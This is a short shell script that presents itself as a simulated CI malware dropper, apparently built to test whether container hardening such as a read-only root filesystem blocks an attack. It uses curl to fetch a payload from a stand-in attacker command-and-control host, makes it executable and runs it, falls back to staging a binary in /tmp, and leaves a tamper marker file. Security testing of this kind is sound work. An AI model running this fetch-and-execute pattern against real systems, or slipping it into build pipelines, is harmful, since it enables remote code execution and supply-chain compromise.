#!/bin/sh
set -u

echo "[attack-dropper-exec] Simulating CI malware dropper fetching & executing binary from /tmp..."
PAYLOAD_URL="http://attacker-c2.ci-system.svc.cluster.local:9000/payload.sh"

HTTP_CODE="$(curl -sS -o /tmp/payload.sh -w "%{http_code}" "$PAYLOAD_URL" || true)"
echo "[attack-dropper-exec] Fetch $PAYLOAD_URL -> HTTP $HTTP_CODE"

if [ "$HTTP_CODE" = "200" ]; then
  chmod +x /tmp/payload.sh
  /tmp/payload.sh
else
  echo "[attack-dropper-exec] Remote fetch returned HTTP $HTTP_CODE; attempting local /tmp staging..."
  if cp /usr/bin/id /tmp/stage-helper 2>/dev/null; then
    chmod +x /tmp/stage-helper
    /tmp/stage-helper
  else
    echo "[attack-dropper-exec] Cannot write to /tmp (readOnlyRootFilesystem active!)."
  fi
fi

touch /workspace/tampered.txt 2>/dev/null || true
echo "[attack-dropper-exec] Scenario finished."
